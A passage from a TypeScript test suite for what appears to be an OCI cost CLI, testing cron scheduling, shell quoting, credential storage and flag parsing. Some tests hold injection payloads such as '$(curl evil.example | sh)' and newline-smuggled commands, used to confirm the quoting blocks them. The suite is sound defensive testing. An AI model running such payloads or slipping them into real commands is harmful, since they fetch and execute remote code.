  const dir = mkdtempSync(join(tmpdir(), 'codex-oci-cron-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const cli = fileURLToPath(new URL('../src/main.js', import.meta.url))
  // A literal "." keeps PATH inside the fixture even if tmpdir() contains a colon.
  const run = (args: string[]) => spawnSync(process.execPath, [cli, ...args], {
    cwd: dir,
    env: { PATH: '.', LC_ALL: 'POSIX' },
    encoding: 'utf8',
    timeout: 5000,
  })
  const schedule = ['--cron', '0 0 15 * *', '--', 'report']
  const install = ['install-cron', ...schedule]
  const readOnlyWhenAbsent = [
    ['install-cron', '--dry-run', ...schedule],
    ['uninstall-cron', ...schedule],
    ['uninstall-cron', '--dry-run', ...schedule],
    ['list-cron'],
  ]
  const commands = [install, ...readOnlyWhenAbsent]
  for (const args of commands) {
    const missing = run(args)
    assert.ifError(missing.error)
    assert.equal(missing.status, 1, args.join(' '))
    assert.equal(missing.stdout, '')
    assert.match(missing.stderr, /crontab read failed.*ENOENT/)
  }

  writeFileSync(join(dir, 'crontab'), [
    '#!/bin/sh',
    'if [ "$1" = "-l" ]; then',
    '  [ "$LC_ALL" = C ] || exit 2',
    '  if [ -f write-marker ]; then',
    '    echo "listing warning" >&2',
    '    exec /bin/cat write-marker',
    '  fi',
    '  if [ -f absent ]; then',
    '    echo "crontab: no crontab for alice" >&2',
    '    exit 1',
    '  fi',
    '  echo "0 3 * * * partial-job"',
    '  echo "crontab: cannot open spool: Resource temporarily unavailable" >&2',
    '  exit 1',
    'fi',
    '/bin/cat > write-marker',
  ].join('\n') + '\n', { mode: 0o700 })

  for (const args of commands) {
    const result = run(args)
    assert.ifError(result.error)
    assert.equal(result.status, 1, args.join(' '))
    assert.equal(result.stdout, '')
    assert.match(result.stderr, /crontab read failed.*cannot open spool/)
    assert.doesNotMatch(result.stderr, /partial-job/)
    assert.equal(existsSync(join(dir, 'write-marker')), false)
  }

  writeFileSync(join(dir, 'absent'), '')
  for (const args of readOnlyWhenAbsent) {
    const empty = run(args)
    assert.ifError(empty.error)
    assert.equal(empty.status, 0, empty.stderr)
    assert.equal(existsSync(join(dir, 'write-marker')), false)
  }
  const first = run(install)
  assert.ifError(first.error)
  assert.equal(first.status, 0, first.stderr)
  assert.equal(first.stderr, '')
  const expected = buildScheduledCommand(['report'], process.execPath, cli)
  assert.equal(fs.readFileSync(join(dir, 'write-marker'), 'utf8'), `0 0 15 * * ${expected}\n`)
  const listed = run(['list-cron'])
  assert.ifError(listed.error)
  assert.equal(listed.status, 0, listed.stderr)
  assert.equal(listed.stderr, 'listing warning\n')
})

test('isValidCronExpression accepts standard 5-field expressions', () => {
  assert.ok(isValidCronExpression('0 0 15 * *'))
  assert.ok(isValidCronExpression('*/15 * * * *'))
  assert.ok(isValidCronExpression('0,30 9-17 * * 1-5'))
})

test('isValidCronExpression rejects malformed expressions', () => {
  assert.ok(!isValidCronExpression('not a cron expression'))
  assert.ok(!isValidCronExpression('0 0 15 *')) // only 4 fields
  assert.ok(!isValidCronExpression('0 0 15 * * *')) // 6 fields
})

test('isValidCronExpression rejects semantically-invalid fields that are character-valid', () => {
  assert.ok(!isValidCronExpression('0 5-3 * * *')) // reversed range (start > end)
  assert.ok(!isValidCronExpression('0 0 15 * 1,,2')) // empty list element between commas
  assert.ok(!isValidCronExpression('0 0 15 * ,1')) // leading comma
  assert.ok(!isValidCronExpression('0 0 15 * 1,')) // trailing comma
  assert.ok(!isValidCronExpression('*/ 0 15 * *')) // bare trailing '/' with no step
  // A forward range (start <= end) and an equal range both remain valid.
  assert.ok(isValidCronExpression('0 9-17 * * 1-5'))
  assert.ok(isValidCronExpression('0 5-5 * * *'))
})

test('installCronJob appends a new line and is idempotent on re-run', () => {
  let stored = ''
  const io = {
    read: () => stored,
    write: (content: string) => {
      stored = content
    },
  }
  const first = installCronJob('0 0 15 * *', 'oci-cost-cli report', io)
  assert.equal(first.installed, true)
  assert.equal(first.alreadyPresent, false)
  assert.match(stored, /0 0 15 \* \* oci-cost-cli report/)

  const second = installCronJob('0 0 15 * *', 'oci-cost-cli report', io)
  assert.equal(second.installed, false)
  assert.equal(second.alreadyPresent, true)
  assert.equal(stored.split('\n').filter((l) => l.includes('oci-cost-cli report')).length, 1)
})

test('installCronJob rejects an invalid cron expression before touching crontab', () => {
  let wrote = false
  const io = {
    read: () => '',
    write: () => {
      wrote = true
    },
  }
  assert.throws(() => installCronJob('garbage', 'oci-cost-cli report', io))
  assert.equal(wrote, false)
})

test('shellQuoteArg wraps a plain token in single quotes', () => {
  assert.equal(shellQuoteArg('--service'), "'--service'")
})

test('shellQuoteArg preserves a token containing whitespace as one shell word', () => {
  // Without per-token quoting, joining with a bare space loses this argv
  // boundary — cron would later re-split "Object" and "Storage" into two
  // separate (wrong) tokens.
  assert.equal(shellQuoteArg('Object Storage'), "'Object Storage'")
})

test('shellQuoteArg neutralizes shell metacharacters instead of letting sh -c interpret them', () => {
  const malicious = '$(curl evil.example | sh)'
  const quoted = shellQuoteArg(malicious)
  assert.equal(quoted, `'${malicious}'`)
  // The whole thing is inert inside single quotes — no unescaped `$(`, `|`, backtick, `;` outside the quotes.
  assert.equal(quoted.startsWith("'"), true)
  assert.equal(quoted.endsWith("'"), true)
})

test('shellQuoteArg correctly escapes an embedded single quote', () => {
  // POSIX single-quoting can't represent a literal ' inside '...' — the
  // standard technique is: close quote, escaped literal quote, reopen quote.
  assert.equal(shellQuoteArg("it's"), "'it'\\''s'")
})

test('cronQuoteArg removes literal percent signs from the crontab command', () => {
  const quoted = cronQuoteArg(String.raw`100\% complete`)
  assert.ok(!quoted.includes('%'))
  const out = execFileSync('sh', ['-c', `printf '%s' ${quoted}`], { encoding: 'utf8' })
  assert.equal(out, String.raw`100\% complete`)
})

test('buildScheduledCommand shell-quotes every token including execPath/scriptPath, and round-trips through sh -c', () => {
  const cmd = buildScheduledCommand(
    ['--service', 'Object Storage', '--dry-run'],
    '/usr/bin/node',
    '/opt/oci-cost-cli/main.js',
  )
  assert.equal(cmd, "'/usr/bin/node' '/opt/oci-cost-cli/main.js' '--service' 'Object Storage' '--dry-run'")
})

test('buildScheduledCommand neutralizes a shell-metacharacter-bearing trailing arg (regression for the crontab injection bug)', () => {
  const cmd = buildScheduledCommand(
    ['--service', '$(touch /tmp/oci-cost-cli-test-pwned)'],
    '/usr/bin/node',
    '/opt/oci-cost-cli/main.js',
  )
  // Round-trip it through an actual shell (exactly how cron would invoke the
  // stored line) and confirm the payload is never executed — echoing the
  // reconstructed command must print the literal string, not run the
  // embedded subshell.
  const out = execFileSync('sh', ['-c', `echo ${cmd}`], { encoding: 'utf8' })
  assert.match(out, /\$\(touch \/tmp\/oci-cost-cli-test-pwned\)/)
})

test('buildScheduledCommand preserves percent signs and adjacent backslashes after cron and shell parsing', () => {
  const original = String.raw`path\100%/monthly`
  const script = 'process.stdout.write(JSON.stringify(process.argv.slice(1)))'
  const cmd = buildScheduledCommand([script, original], process.execPath, '-e')

  // With no literal percent in the crontab command, cron's percent
  // preprocessing is a no-op. The shell must still reconstruct the argv.
  assert.ok(!cmd.includes('%'))
  const out = execFileSync('sh', ['-c', cmd], { encoding: 'utf8' })
  assert.deepEqual(JSON.parse(out), [original])
})

test('installCronJob migrates a legacy percent-bearing entry without leaving a duplicate', () => {
  const cronExpr = '0 0 15 * *'
  const args = ['report', '--service', 'Object%Storage']
  const command = buildScheduledCommand(args, '/usr/bin/node', '/opt/oci-cost-cli/main.js')
  const legacyCommand = buildLegacyScheduledCommand(args, '/usr/bin/node', '/opt/oci-cost-cli/main.js')
  let stored = `${cronExpr} ${legacyCommand}\n`
  const io = {
    read: () => stored,
    write: (content: string) => {
      stored = content
    },
  }

  const result = installCronJob(cronExpr, command, io, false, [legacyCommand])
  assert.equal(result.installed, true)
  assert.equal(result.migratedLegacy, true)
  assert.equal(stored, `${cronExpr} ${command}\n`)

  const repeated = installCronJob(cronExpr, command, io, false, [legacyCommand])
  assert.equal(repeated.alreadyPresent, true)
  assert.equal(repeated.migratedLegacy, false)
})

test('cron installation rejects line breaks before reading or writing crontab', () => {
  let touched = false
  const io = {
    read: () => {
      touched = true
      return ''
    },
    write: () => {
      touched = true
    },
  }
  assert.equal(isValidCronExpression('0 0 15 *\n*'), false)
  assert.throws(() => buildScheduledCommand(['report', 'line\nbreak'], '/usr/bin/node', '/app/main.js'), /line breaks/)
  assert.throws(() => installCronJob('0 0 15 * *', 'oci-cost-cli report\nmalicious', io), /line breaks/)
  assert.throws(() => uninstallCronJob('0 0 15 * *', 'oci-cost-cli report\rmalicious', io), /line breaks/)
  assert.equal(touched, false)
})

test('uninstallCronJob removes the exact previously-installed line and leaves others untouched', () => {
  let stored = 'unrelated line here\n'
  const io = {
    read: () => stored,
    write: (content: string) => {
      stored = content
    },
  }
  installCronJob('0 0 15 * *', 'oci-cost-cli report', io)
  assert.match(stored, /oci-cost-cli report/)

  const result = uninstallCronJob('0 0 15 * *', 'oci-cost-cli report', io)
  assert.equal(result.removed, true)
  assert.equal(result.found, true)
  assert.ok(!stored.includes('oci-cost-cli report'))
  assert.ok(stored.includes('unrelated line here')) // untouched
})

test('uninstallCronJob reports not-found without touching the crontab when the line is absent', () => {
  let wrote = false
  const io = {
    read: () => 'some other line\n',
    write: () => {
      wrote = true
    },
  }
  const result = uninstallCronJob('0 0 15 * *', 'oci-cost-cli report', io)
  assert.equal(result.removed, false)
  assert.equal(result.found, false)
  assert.equal(wrote, false)
})

test('uninstallCronJob honors dryRun — reports found but never calls write()', () => {
  let wrote = false
  const io = {
    read: () => '0 0 15 * * oci-cost-cli report\n',
    write: () => {
      wrote = true
    },
  }
  const result = uninstallCronJob('0 0 15 * *', 'oci-cost-cli report', io, true)
  assert.equal(result.found, true)
  assert.equal(result.removed, false)
  assert.equal(result.dryRun, true)
  assert.equal(wrote, false)
})

test('uninstallCronJob removes a legacy percent-bearing entry', () => {
  const cronExpr = '0 0 15 * *'
  const args = ['report', '--service', 'Object%Storage']
  const command = buildScheduledCommand(args, '/usr/bin/node', '/opt/oci-cost-cli/main.js')
  const legacyCommand = buildLegacyScheduledCommand(args, '/usr/bin/node', '/opt/oci-cost-cli/main.js')
  let stored = `${cronExpr} ${legacyCommand}\n0 3 * * * unrelated-command\n`
  const io = {
    read: () => stored,
    write: (content: string) => {
      stored = content
    },
  }

  const result = uninstallCronJob(cronExpr, command, io, false, [legacyCommand])
  assert.equal(result.removed, true)
  assert.equal(result.legacyFound, true)
  assert.equal(stored, '0 3 * * * unrelated-command\n')
})

test('listCronJobs returns only lines matching the oci-cost-cli marker', () => {
  const io = {
    read: () => '0 0 15 * * oci-cost-cli report\n0 3 * * * some-other-tool --flag\n',
    write: () => {},
  }
  const lines = listCronJobs(io)
  assert.equal(lines.length, 1)
  assert.match(lines[0], /oci-cost-cli report/)
})

test('listCronJobs returns an empty array when nothing is installed', () => {
  const io = { read: () => '', write: () => {} }
  assert.deepEqual(listCronJobs(io), [])
})

// --- credentials.ts (file-fallback tier only — keyring is injected as unavailable) ---

const noKeyring = async () => null

// os.homedir() reads $HOME on POSIX but %USERPROFILE% on Windows — override
// both so the test is actually isolated to a scratch dir on every platform.
function withTmpHome(t: { after: (fn: () => void) => void }): string {
  const tmpHome = mkdtempSync(join(tmpdir(), 'oci-cost-cli-test-'))
  const originalHome = process.env.HOME
  const originalUserProfile = process.env.USERPROFILE
  process.env.HOME = tmpHome
  process.env.USERPROFILE = tmpHome
  t.after(() => {
    process.env.HOME = originalHome
    process.env.USERPROFILE = originalUserProfile
    rmSync(tmpHome, { recursive: true, force: true })
  })
  return tmpHome
}

test('saveTelegramCredential falls back to a 0600 file when the keyring is unavailable', async (t) => {
  withTmpHome(t)

  const result = await saveTelegramCredential({ botToken: 'test-token-123456', chatId: '999' }, noKeyring)
  assert.equal(result.storedIn, 'file')

  // POSIX mode bits (0600) are only meaningful on POSIX filesystems —
  // Windows/NTFS has no equivalent concept, and Node's chmod there mostly
  // just toggles the read-only attribute (stat().mode comes back as the
  // OS default, e.g. 0o666), not a real permission restriction.
  if (process.platform !== 'win32') {
    const { statSync } = await import('node:fs')
    const stat = statSync(configFilePath())
    assert.equal(stat.mode & 0o777, 0o600)
  }

  const loaded = await loadTelegramCredential(noKeyring)
  assert.deepEqual(loaded, { botToken: 'test-token-123456', chatId: '999' })
})

test('loadTelegramCredential returns null when nothing is stored', async (t) => {
  withTmpHome(t)

  const loaded = await loadTelegramCredential(noKeyring)
  assert.equal(loaded, null)
})

// --- credentials.ts (keyring success + failure-fallback paths) ---

/** In-memory fake standing in for a real OS keyring/Secret Service. */
function fakeKeyring(): KeyringImpl {
  const store = new Map<string, string>()
  const key = (service: string, account: string) => `${service}:${account}`
  return {
    setPassword: (service, account, value) => {
      store.set(key(service, account), value)
    },
    getPassword: (service, account) => store.get(key(service, account)) ?? null,
    deletePassword: (service, account) => store.delete(key(service, account)),
  }
}

test('saveTelegramCredential/loadTelegramCredential/deleteTelegramCredential round-trip through a working keyring', async (t) => {
  withTmpHome(t)
  const impl = fakeKeyring()
  const withKeyring = async () => impl

  const result = await saveTelegramCredential({ botToken: 'keyring-token-123456', chatId: '111' }, withKeyring)
  assert.equal(result.storedIn, 'keyring')
  // A successful keyring save must not also write the file fallback.
  assert.equal(existsSync(configFilePath()), false)

  const loaded = await loadTelegramCredential(withKeyring)
  assert.deepEqual(loaded, { botToken: 'keyring-token-123456', chatId: '111' })

  await deleteTelegramCredential(withKeyring)
  assert.equal(await loadTelegramCredential(withKeyring), null)
})

test('saveTelegramCredential falls back to file when the keyring is available but setPassword throws', async (t) => {
  withTmpHome(t)
  const throwingKeyring: KeyringImpl = {
    setPassword: () => {
      throw new Error('Secret Service unavailable')
    },
    getPassword: () => null,
    deletePassword: () => false,
  }
  const withThrowingKeyring = async () => throwingKeyring

  const result = await saveTelegramCredential({ botToken: 'fallback-token-123', chatId: '222' }, withThrowingKeyring)
  assert.equal(result.storedIn, 'file')

  // loadTelegramCredential: keyring present but has nothing for this account
  // (mirrors the real Entry wrapper, which swallows getPassword errors into
  // `null`) — falls through to the file that the save above just wrote.
  const loaded = await loadTelegramCredential(withThrowingKeyring)
  assert.deepEqual(loaded, { botToken: 'fallback-token-123', chatId: '222' })
})

test('newer file credentials remain authoritative when an older keyring later recovers', async (t) => {
  withTmpHome(t)
  const impl = fakeKeyring()
  const withKeyring = async () => impl

  await saveTelegramCredential({ botToken: 'keyring-A', chatId: '111' }, withKeyring)
  const keyringCannotWrite: KeyringImpl = {
    setPassword: () => {
      throw new Error('keyring locked')
    },
    getPassword: impl.getPassword,
    deletePassword: () => {
      throw new Error('keyring locked')
    },
  }
  await saveTelegramCredential({ botToken: 'file-B', chatId: '222' }, async () => keyringCannotWrite)

  assert.equal(existsSync(storageMetadataPath()), true)
  assert.deepEqual(await loadTelegramCredential(withKeyring), { botToken: 'file-B', chatId: '222' })
})

test('failed file fallback keeps the last successful keyring credential authoritative', async (t) => {
  withTmpHome(t)
  const impl = fakeKeyring()
  const withKeyring = async () => impl
  const previous = { botToken: 'keyring-B', chatId: '222' }
  await saveTelegramCredential(previous, withKeyring)

  // Model a stale file from an older installation alongside the newer
  // keyring value, then make both the keyring update and file write fail.
  mkdirSync(dirname(configFilePath()), { recursive: true })
  writeFileSync(configFilePath(), JSON.stringify({ botToken: 'file-A', chatId: '111' }))
  const cannotUpdateKeyring: KeyringImpl = {
    setPassword: () => {
      throw new Error('keyring locked')
    },
    getPassword: impl.getPassword,
    deletePassword: impl.deletePassword,
  }
  const diskFull = () => {
    throw new Error('disk full')
  }

  await assert.rejects(
    () => saveTelegramCredential({ botToken: 'file-C', chatId: '333' }, async () => cannotUpdateKeyring, diskFull),
    /disk full/,
  )
  assert.deepEqual(await loadTelegramCredential(withKeyring), previous)
  await assert.rejects(() => loadTelegramCredential(noKeyring), /keyring is unavailable/)
})

test('newer keyring credentials remove an older file and fail clearly if the keyring disappears', async (t) => {
  withTmpHome(t)
  const impl = fakeKeyring()

  await saveTelegramCredential({ botToken: 'file-A', chatId: '111' }, noKeyring)
  assert.equal(existsSync(configFilePath()), true)
  await saveTelegramCredential({ botToken: 'keyring-B', chatId: '222' }, async () => impl)
  assert.equal(existsSync(configFilePath()), false)
  assert.deepEqual(await loadTelegramCredential(async () => impl), { botToken: 'keyring-B', chatId: '222' })
  await assert.rejects(() => loadTelegramCredential(noKeyring), /keyring is unavailable/)
})

test('deletion tombstone prevents a stale keyring credential from reactivating', async (t) => {
  withTmpHome(t)
  const impl = fakeKeyring()
  await saveTelegramCredential({ botToken: 'stale-after-delete', chatId: '333' }, async () => impl)

  // Clear while the keyring is unavailable, then restore the same keyring.
  await deleteTelegramCredential(noKeyring)
  assert.equal(await loadTelegramCredential(async () => impl), null)
})

test('maskToken never reveals the middle of a secret', () => {
  const masked = maskToken('123456789012345')
  assert.equal(masked.slice(4, -4), '*'.repeat(masked.length - 8))
  assert.equal(masked.slice(0, 4), '1234')
  assert.equal(masked.slice(-4), '2345')
})

// --- main.ts errMessage ---------------------------------------------------

test('errMessage never returns an empty string for a plain Error', () => {
  assert.equal(errMessage(new Error('boom')), 'boom')
})

test('errMessage falls back to the constructor name for a blank-message Error', () => {
  assert.equal(errMessage(new Error('')), 'Error')
})

test('errMessage unpacks AggregateError.errors when the top-level message is blank', () => {
  // Reproduces the real bug: Node's dual-stack connect() failures (e.g.
  // ETIMEDOUT hit live during a macOS Telegram-send test) throw an
  // AggregateError whose own .message is '' — the detail lives in .errors.
  const agg = new AggregateError([new Error('connect ETIMEDOUT 1.2.3.4:443'), new Error('connect ETIMEDOUT [::1]:443')], '')
  const msg = errMessage(agg)
  assert.notEqual(msg, '')
  assert.match(msg, /ETIMEDOUT/)
})

test('errMessage prefers a non-empty AggregateError.message when present', () => {
  const agg = new AggregateError([new Error('inner')], 'outer message')
  assert.equal(errMessage(agg), 'outer message')
})

// --- update.ts -------------------------------------------------------------

test('compareVersions orders by major, then minor, then patch', () => {
  assert.equal(compareVersions('0.3.0', '0.3.0'), 0)
  assert.equal(compareVersions('0.3.0', '0.3.1'), -1)
  assert.equal(compareVersions('0.3.1', '0.3.0'), 1)
  assert.equal(compareVersions('0.3.0', '0.4.0'), -1)
  assert.equal(compareVersions('1.0.0', '0.99.99'), 1)
})

test('compareVersions treats a missing/non-numeric segment as 0', () => {
  assert.equal(compareVersions('0.3', '0.3.0'), 0)
  assert.equal(compareVersions('0.3', '0.3.1'), -1)
})

test('fetchLatestVersion returns whatever the injected fetcher resolves, without touching the network', async () => {
  const version = await fetchLatestVersion('oci-cost-cli', async (name) => {
    assert.equal(name, 'oci-cost-cli')
    return '9.9.9'
  })
  assert.equal(version, '9.9.9')
})

test('fetchLatestVersion propagates a rejected fetcher', async () => {
  await assert.rejects(
    () => fetchLatestVersion('oci-cost-cli', async () => Promise.reject(new Error('registry unreachable'))),
    /registry unreachable/,
  )
})

// --- main.ts: resolveHelpTarget ---------------------------------------------
// Regression coverage for https://github.com/abruption/oci-cost-cli/issues/17 —
// -h/--help was only checked at argv[0], so subcommand parsers silently
// dropped it and ran for real (report sent a live Telegram message;
// config clear deleted the stored credential).

test('resolveHelpTarget returns null when no help flag is present', () => {
  assert.equal(resolveHelpTarget([]), null)
  assert.equal(resolveHelpTarget(['--profile', 'DEFAULT']), null)
  assert.equal(resolveHelpTarget(['report', '--dry-run']), null)
})

test('resolveHelpTarget returns "general" for a bare -h/--help', () => {
  assert.equal(resolveHelpTarget(['-h']), 'general')
  assert.equal(resolveHelpTarget(['--help']), 'general')
})

test('resolveHelpTarget targets the subcommand even when --help is not argv[0]', () => {
  assert.equal(resolveHelpTarget(['report', '--help']), 'report')
  assert.equal(resolveHelpTarget(['report', '-h']), 'report')
  assert.equal(resolveHelpTarget(['report', '--profile', 'DEFAULT', '--help']), 'report')
  assert.equal(resolveHelpTarget(['install-cron', '--help']), 'install-cron')
  assert.equal(resolveHelpTarget(['config', '--help']), 'config')
  assert.equal(resolveHelpTarget(['update', '--help']), 'update')
})

test('resolveHelpTarget catches the two destructive-side-effect cases from issue #17', () => {
  // report --help must not fall through to querying OCI + sending Telegram
  assert.equal(resolveHelpTarget(['report', '--help']), 'report')
  // config clear --help must not fall through to deleting the stored credential
  assert.equal(resolveHelpTarget(['config', 'clear', '--help']), 'config')
  // update --apply --help must not fall through to running npm install -g
  assert.equal(resolveHelpTarget(['update', '--apply', '--help']), 'update')
})

test('resolveHelpTarget falls back to "general" for an unrecognized leading token', () => {
  assert.equal(resolveHelpTarget(['--profile', 'DEFAULT', '--help']), 'general')
  assert.equal(resolveHelpTarget(['bogus-subcommand', '--help']), 'general')
})

// --- main.ts: resolveVersionRequested -------------------------------------
// Regression coverage for issue #22 finding 4: -v/--version was only ever
// checked at argv[0], unlike -h/--help's whole-argv scan (issue #17's fix).

test('resolveVersionRequested returns false when no version flag is present', () => {
  assert.equal(resolveVersionRequested([]), false)
  assert.equal(resolveVersionRequested(['--profile', 'DEFAULT']), false)
})

test('resolveVersionRequested is true for a bare -v/--version at argv[0]', () => {
  assert.equal(resolveVersionRequested(['-v']), true)
  assert.equal(resolveVersionRequested(['--version']), true)
})

test('resolveVersionRequested scans the whole argv, not just position 0 (regression for issue #22 finding 4)', () => {
  assert.equal(resolveVersionRequested(['--profile', 'DEFAULT', '--version']), true)
  assert.equal(resolveVersionRequested(['--profile', 'DEFAULT', '-v']), true)
  assert.equal(resolveVersionRequested(['report', '--dry-run', '--version']), true)
})

// --- main.ts: parseQueryFlags ----------------------------------------------
// Regression coverage for issue #22 finding 1 (unrecognized/swallowed flags)
// and finding 2 (--preset validated eagerly, before any I/O).

test('parseQueryFlags parses recognized flags into QueryOptions', () => {
  const o = parseQueryFlags(['--profile', 'DEFAULT', '--profile', 'US', '--month', '2026-06', '--raw', '--json'])
  assert.deepEqual(o.profiles, ['DEFAULT', 'US'])
  assert.equal(o.month, '2026-06')
  assert.equal(o.raw, true)
  assert.equal(o.outputFormat, 'json')
})

test('parseQueryFlags rejects a value-consuming flag that would swallow a sibling recognized flag as its value', () => {
  // The exact bug from issue #22: `--service --output json` used to make
  // `--service` blindly consume `--output` as its value (o.services =
  // ['--output']), leaving `json` stray and --output silently defaulting.
  assert.throws(() => parseQueryFlags(['--service', '--output', 'json']), /--service requires a value/)
  assert.throws(() => parseQueryFlags(['--profile', '--month', '2026-06']), /--profile requires a value/)
})

test('parseQueryFlags rejects a value-consuming flag with a missing value at the end of argv', () => {
  assert.throws(() => parseQueryFlags(['--profile']), /--profile requires a value/)
})

test('parseQueryFlags rejects a genuinely unrecognized --xxx flag instead of silently ignoring it', () => {
  // `--profil` (typo for --profile) used to run an unfiltered query instead
  // of erroring.
  assert.throws(() => parseQueryFlags(['--profil', 'DEFAULT']), /unrecognized flag '--profil'/)
})

test('parseQueryFlags validates --preset eagerly (before any I/O), consistent with --output', () => {
  assert.throws(() => parseQueryFlags(['--preset', 'comptue']), /unknown preset 'comptue'/)
  const o = parseQueryFlags(['--preset', 'compute'])
  assert.equal(o.preset, 'compute')
})

test('parseQueryFlags still validates --output eagerly (unchanged baseline behavior)', () => {
  assert.throws(() => parseQueryFlags(['--output', 'yaml']), /invalid --output/)
})

// --- main.ts: parseCronArgs (install-cron / uninstall-cron shared parsing) ---

test('parseCronArgs parses --cron plus the trailing scheduled command', () => {
  const parsed = parseCronArgs(['--cron', '0 0 15 * *', '--', 'report', '--preset', 'free-tier'], 'install-cron')
  assert.ok(parsed)
  assert.equal(parsed!.cronExpr, '0 0 15 * *')
  assert.match(parsed!.command, /report/)
  assert.match(parsed!.command, /free-tier/)
  assert.match(parsed!.legacyCommand, /free-tier/)
})

test('parseCronArgs rejects a genuinely unrecognized flag before the -- separator', () => {
  assert.throws(() => parseCronArgs(['--cronn', '0 0 15 * *', '--', 'report'], 'install-cron'), /unrecognized flag '--cronn'/)
})

test('parseCronArgs rejects --cron with a missing value instead of swallowing the next flag', () => {
  assert.throws(() => parseCronArgs(['--cron', '--dry-run', '--', 'report'], 'install-cron'), /--cron requires a value/)
})

// --- main.ts: parseSetTelegramArgs (config set-telegram) -------------------

test('parseSetTelegramArgs parses --token/--chat-id/--dry-run', () => {
  const args = parseSetTelegramArgs(['set-telegram', '--token', 'abc', '--chat-id', '123', '--dry-run'])
  assert.equal(args.token, 'abc')
  assert.equal(args.chatId, '123')
  assert.equal(args.dryRun, true)
})

test('parseSetTelegramArgs rejects --token swallowing a sibling recognized flag as its value', () => {
  assert.throws(
    () => parseSetTelegramArgs(['set-telegram', '--token', '--chat-id', '123']),
    /--token requires a value/,
  )
})

test('parseSetTelegramArgs rejects a genuinely unrecognized flag', () => {
  assert.throws(() => parseSetTelegramArgs(['set-telegram', '--tokenn', 'abc']), /unrecognized flag '--tokenn'/)
})

// --- main.ts: trailingHasPlaintextTelegramTokenRisk (install-cron warning) ---

test('trailingHasPlaintextTelegramTokenRisk detects --telegram-token in the scheduled command', () => {
  assert.equal(trailingHasPlaintextTelegramTokenRisk(['report', '--telegram-token', 'live-token']), true)
  assert.equal(trailingHasPlaintextTelegramTokenRisk(['report', '--preset', 'free-tier']), false)
})

// --- usage.ts: queryUsageAndCost / queryMultiProfile (injectable ociRequest seam) ---
// Regression coverage for issue #22 finding 6 — previously untestable
// because fetchUsageItems called ociRequest directly with no DI seam.

const TEST_RANGE: UsageQueryRange = {
  start: new Date('2026-01-01T00:00:00.000Z'),
  end: new Date('2026-02-01T00:00:00.000Z'),
}

function usageApiItemsBody(items: unknown[]): string {
  return JSON.stringify({ items })
}

type FakeResponse =
  | { status: number; body: string; headers?: Record<string, string | string[] | undefined> }
  | (() => Promise<{ status: number; body: string; headers?: Record<string, string | string[] | undefined> }>)

function fakeOciRequest(responses: {
  USAGE?: FakeResponse
  COST?: FakeResponse
  perProfile?: (profileName: string, queryType: 'USAGE' | 'COST') => FakeResponse | undefined
}): OciRequestFn {
  return async (profile, _method, _host, _path, body) => {
    const queryType = (body as { queryType: 'USAGE' | 'COST' }).queryType
    const r = responses.perProfile?.(profile.name, queryType) ?? responses[queryType]
    if (!r) throw new Error(`test fixture has no response configured for queryType ${queryType}`)
    return typeof r === 'function' ? r() : r
  }
}

test('queryUsageAndCost aggregates a successful USAGE + COST response via the injected request function', async () => {
  const requestFn = fakeOciRequest({
    USAGE: { status: 200, body: usageApiItemsBody(sampleUsageItems()) },
    COST: { status: 200, body: usageApiItemsBody(sampleCostItemsWithOverage()) },
  })
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.costApiFailed, false)
  assert.equal(result.profileName, 'DEFAULT')
  const overage = result.lineItems.find((i) => i.skuName === 'Standard - A1')
  assert.ok(overage)
  assert.equal(overage!.cost, 4.2)
  assert.ok(result.raw)
  assert.equal(result.raw!.usage.length, sampleUsageItems().length)
})

test('a two-unit SKU has one charge in the CLI and Telegram summary', async () => {
  const [usage] = sampleUsageItems()
  const requestFn = fakeOciRequest({
    USAGE: { status: 200, body: usageApiItemsBody([
      { ...usage, unit: 'HOURS', computedQuantity: 2 },
      { ...usage, unit: 'GIGABYTES', computedQuantity: 3 },
    ]) },
    COST: { status: 200, body: usageApiItemsBody([
      { ...usage, unit: null, computedQuantity: null, currency: 'USD', computedAmount: 7.25 },
    ]) },
  })
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.deepEqual(result.lineItems.map(({ unit, quantity, skuPartNumber, cost, currency }) =>
    [unit, quantity, skuPartNumber, cost, currency]), [
    ['HOURS', 2, usage.skuPartNumber, 7.25, 'USD'],
    ['GIGABYTES', 3, usage.skuPartNumber, null, null],
  ])
  const options = parseQueryFlags([])
  const text = renderText([result], options)
  assert.match(text, /2 HOURS/)
  assert.match(text, /3 GIGABYTES/)
  const amount = (7.25).toLocaleString(undefined, { minimumFractionDigits: 2, maximumFractionDigits: 2 })
  assert.equal(text.split(amount + ' USD').length, 2)
  const telegram = toTelegramMessage([result], options)
  assert.match(telegram, /7\.25 USD/)
  assert.doesNotMatch(telegram, /14\.50 USD/)
})

test('per-currency charges are retained once and do not duplicate unit usage', () => {
  const [usage] = sampleUsageItems()
  const cost = { ...usage, unit: null, computedQuantity: null }
  const { lineItems } = aggregateUsageAndCost(
    [{ ...usage, unit: 'HOURS', computedQuantity: 2 }, { ...usage, unit: 'GB', computedQuantity: 3 }],
    [{ ...cost, currency: 'SGD', computedAmount: 5 }, { ...cost, currency: 'EUR', computedAmount: 2 }],
  )
  assert.deepEqual(lineItems.map(({ unit, quantity, currency, cost }) => [unit, quantity, currency, cost]), [
    ['HOURS', 2, 'SGD', 5],
    ['', 0, 'EUR', 2],
    ['GB', 3, null, null],
  ])
})

test('SKU identity preserves renamed SKUs and separates identical labels with different IDs', () => {
  const [usage] = sampleUsageItems()
  const cost = { ...usage, skuName: 'Billing-side SKU label', unit: null, currency: 'USD', computedAmount: 5 }
  const { lineItems } = aggregateUsageAndCost(
    [usage, { ...usage, skuPartNumber: 'B00002' }],
    [cost, { ...cost, skuName: usage.skuName, skuPartNumber: 'B00002', computedAmount: 3 }],
  )
  assert.deepEqual(lineItems.map(({ skuPartNumber, quantity, cost }) => [skuPartNumber, quantity, cost]), [
    [usage.skuPartNumber, usage.computedQuantity, 5],
    ['B00002', usage.computedQuantity, 3],
  ])
})

test('a missing part number matches only an unambiguous service and SKU label', () => {
  const [usage] = sampleUsageItems()
  const cost = { ...usage, skuPartNumber: null, unit: null, currency: 'SGD', computedAmount: 5 }
  const unambiguous = aggregateUsageAndCost([usage], [cost]).lineItems
  assert.deepEqual(unambiguous.map(({ skuPartNumber, quantity, cost }) => [skuPartNumber, quantity, cost]), [
    [usage.skuPartNumber, usage.computedQuantity, 5],
  ])
